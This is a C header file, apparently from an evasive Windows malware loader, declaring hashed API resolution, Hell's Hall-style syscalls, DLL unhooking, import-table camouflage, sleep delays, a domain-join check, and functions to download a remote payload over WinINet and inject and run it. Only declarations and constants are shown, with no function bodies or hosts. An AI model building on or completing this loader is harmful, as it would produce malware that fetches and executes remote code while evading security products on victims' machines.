#pragma once

#ifndef HELPER_H
#define HELPER_H

#include "Structs.h"
#include "HellsHall.h"

typedef enum _NETSETUP_NAME_TYPE {
    NetSetupUnknown = 0,NetSetupMachine,NetSetupWorkgroup,NetSetupDomain,NetSetupNonExistentDomain,
    NetSetupDnsMachine
  } NETSETUP_NAME_TYPE,*PNETSETUP_NAME_TYPE;

typedef enum _NETSETUP_JOIN_STATUS {
    NetSetupUnknownStatus = 0,NetSetupUnjoined,NetSetupWorkgroupName,NetSetupDomainName
  } NETSETUP_JOIN_STATUS,*PNETSETUP_JOIN_STATUS;


#define H_KEY   0x58386D
#define ntdll_HSH       0x8498662D
#define kernel32_HSH    0x6ABEA76F
#define user32_HSH      0x0210A2C6
#define wininet_HSH     0xC7AC5D9A
#define LdrLoadDll_HSH  0x186E419F
#define LoadLibraryA_HSH        0x3F9985E0
#define InternetOpenW_HSH       0x2E9A2501
#define InternetOpenUrlW_HSH    0xF5E988DC
#define HttpQueryInfoW_HSH      0xF639B09A
#define InternetReadFile_HSH    0x6C98A098
#define InternetCloseHandle_HSH         0xE5412549
#define InternetSetOptionW_HSH  0xBED631D2

// New Way of declaring hashes, to get these, Helper.c has a PrintHashes func in debug mode
#define netapi32dll_CRC32        0x46D97F01
#define NetGetJoinInformation_CRC32      0xDF3F7AC5
#define NetApiBufferFree_CRC32   0xC647C870
#define wsprintfW_CRC32          0x204535BB
#define HeapFree_CRC32   0xB0AED0C4
#define HeapFree_CRC32   0xB0AED0C4
#define GetTickCount64_CRC32     0x5127D765
#define HeapAlloc_CRC32          0x5E83251F
#define GetProcessHeap_CRC32     0x40AE7A00
#define LocalAlloc_CRC32         0x8B6D9AE4
#define RtlAllocateHeap_CRC32    0xA18C6119


typedef LPVOID HINTERNET;
typedef HINTERNET* LPHINTERNET;

//
// access types for InternetOpen()
//

#define INTERNET_OPEN_TYPE_PRECONFIG                    0   // use registry configuration
#define INTERNET_OPEN_TYPE_DIRECT                       1   // direct to net
#define INTERNET_OPEN_TYPE_PROXY                        3   // via named proxy
#define INTERNET_OPEN_TYPE_PRECONFIG_WITH_NO_AUTOPROXY  4   // prevent using java/script/INS


//
// old names for access types
//

#define PRE_CONFIG_INTERNET_ACCESS  INTERNET_OPEN_TYPE_PRECONFIG
#define LOCAL_INTERNET_ACCESS       INTERNET_OPEN_TYPE_DIRECT
#define CERN_PROXY_INTERNET_ACCESS  INTERNET_OPEN_TYPE_PROXY
#define HTTP_QUERY_CONTENT_LENGTH               5
#define HTTP_QUERY_FLAG_NUMBER                  0x20000000
#define INTERNET_OPTION_SETTINGS_CHANGED        39
#define INTERNET_FLAG_SECURE            0x00800000  // use PCT/SSL if applicable (HTTP)
#define INTERNET_FLAG_HYPERLINK 0x00000400
#define INTERNET_FLAG_IGNORE_CERT_DATE_INVALID 0x00002000

//typedef int (WINAPI* fnMessageBoxA)(HWND hwnd, LPCSTR lpText, LPCSTR lpCaption, UINT Utype);

#define HTTP_QUERY_STATUS_CODE                  19


// Func resolves

typedef HMODULE(WINAPI* fnLoadLibraryA)(IN LPCSTR lpLibFileName);
typedef BOOL(WINAPI* fnGetThreadContext)(_In_ HANDLE hThread, _Inout_ LPCONTEXT lpContext);
typedef NTSTATUS(WINAPI* fnLdrLoadDll)(PWSTR pDllPath, PULONG pDllCharacteristics, PUNICODE_STRING pDllName, PVOID* ppDllHandle);

typedef HINTERNET (WINAPI* fnInternetOpenW)(LPCWSTR lpszAgent,DWORD dwAccessType,LPCWSTR lpszProxy,LPCWSTR lpszProxyBypass,DWORD dwFlags);
typedef HINTERNET (WINAPI* fnInternetOpenUrlW)(HINTERNET hInternet,LPCWSTR lpszUrl,LPCWSTR lpszHeaders,DWORD dwHeadersLength,DWORD dwFlags,DWORD_PTR dwContext);
typedef BOOL (WINAPI* fnHttpQueryInfoW)(HINTERNET hRequest,DWORD dwInfoLevel,LPVOID lpBuffer,LPDWORD lpdwBufferLength,LPDWORD lpdwIndex);
typedef BOOL (WINAPI* fnInternetCloseHandle)(HINTERNET hInternet);
typedef BOOL (WINAPI* fnInternetReadFile)(HINTERNET hFile,LPVOID lpBuffer,DWORD dwNumberOfBytesToRead,LPDWORD lpdwNumberOfBytesRead);
typedef BOOL (WINAPI* fnInternetSetOptionW)(HINTERNET hInternet,DWORD dwOption,LPVOID lpBuffer,DWORD dwBufferLength);

typedef DWORD (WINAPI * fnNetGetJoinInformation)(LPCWSTR lpServer,LPWSTR *lpNameBuffer,PNETSETUP_JOIN_STATUS BufferType);
typedef DWORD (WINAPI * fnNetApiBufferFree)(LPVOID Buffer);

typedef int (WINAPI* fnwsprintfW)(LPWSTR unnamedParam1,LPCWSTR  unnamedParam2,...);
typedef BOOL(WINAPI* fnHeapFree)(HANDLE hHeap, DWORD dwFlags, LPVOID lpMem);
typedef HANDLE(WINAPI* fnGetProcessHeap)(VOID);
typedef LPVOID(WINAPI* fnHeapAlloc)(HANDLE, DWORD, SIZE_T);
typedef PVOID(NTAPI* fnRtlAllocateHeap)(PVOID  HeapHandle,ULONG  Flags,SIZE_T Size);
typedef ULONGLONG(WINAPI* fnGetTickCount64)();
typedef HLOCAL(WINAPI* fnLocalAlloc)(UINT uFlags, SIZE_T uBytes);

// struct for helper init
typedef struct _API_LOADER {
    fnHeapFree pHeapFree;
    fnRtlAllocateHeap pRtlAllocateHeap;
    fnGetProcessHeap pGetProcessHeap;
    fnGetTickCount64 pGetTickCount64;
    fnLocalAlloc    pLocalAlloc;
    fnLoadLibraryA  pLoadLibraryA;
    fnwsprintfW     pWsprintfW;
    fnLdrLoadDll    pLdrLoadDll;
    fnInternetOpenW pInternetOpenW;
    fnInternetOpenUrlW pInternetOpenUrlW;
    fnHttpQueryInfoW pHttpQueryInfoW;
    fnInternetCloseHandle pInternetCloseHandle;
    fnInternetSetOptionW pInternetSetOptionW;
    fnInternetReadFile pInternetReadFile;
    fnNetGetJoinInformation pNetGetJoinInformation;
    fnNetApiBufferFree pNetApiBufferFree;

    BOOL    init;
    BOOL    loadlibraryInit; // this is helpful to check if LoadLibrary is already loaded, it will be the first funct

}API_LOADER, *PAPI_LOADER;




// struct for global Modules addresses (avoids constantly having to load same module)
// Will hold ntdll, kernel32, user32, wininet, netapi32
#define G_MODULE_COUNT 5
typedef struct _MODULE_HANDLE_LIST {
    HMODULE h_ndtll;
    HMODULE h_kernel32;
    HMODULE h_user32;
    HMODULE h_wininet;
    HMODULE h_netapi32;
    BOOL    init;
}MODULE_HANDLE_LIST, *PMODULE_HANDLE_LIST;


//setup
BOOL InitializeNtSyscalls(PNTAPI_FUNC g_Nt);
VOID DelayExecution(IN FLOAT fMinutes, PNTAPI_FUNC g_Nt);
BOOL UnhookAllDllsViaKnownDllsDir(PNTAPI_FUNC g_Nt);
BOOL InitModuleList(PMODULE_HANDLE_LIST g_ModuleList);
BOOL InitAPILoader(API_LOADER* g_API, PMODULE_HANDLE_LIST g_ModuleList);


UINT32 CRC32B_2(LPCSTR cString);

LPVOID LdrLoadDll(IN LPWSTR ModuleName);
HMODULE GetModH(IN UINT32 uModuleHash);
FARPROC CustomGetProcA(IN HMODULE hModule, IN UINT32 uApiHash);
BOOL FetchPayload(OUT PBYTE* ppPayload, OUT SIZE_T* pPayloadSize);
void* MemCopy(void* dest, const void* src, size_t count);
void _ZeroMemory(void* dest, size_t count);
void PrintHashes();
VOID IatCamouflage();

BOOL InjectPayload(IN PBYTE pPayload, IN SIZE_T sPayloadSize, OUT PBYTE* pInjectedPayload);
BOOL Run(HANDLE hThread, HANDLE hProcess,PVOID* pPaddress, ULONG_PTR uParameter, _In_opt_ BOOL isDll);
VOID RtlInitUnicodeString(OUT PUNICODE_STRING DestinationString, IN PCWSTR SourceString);

BOOL IsDomainJoined();






// Globals
extern NTAPI_FUNC g_Nt;
extern API_LOADER g_API;
extern MODULE_HANDLE_LIST g_Modules;
#endif //HELPER_H

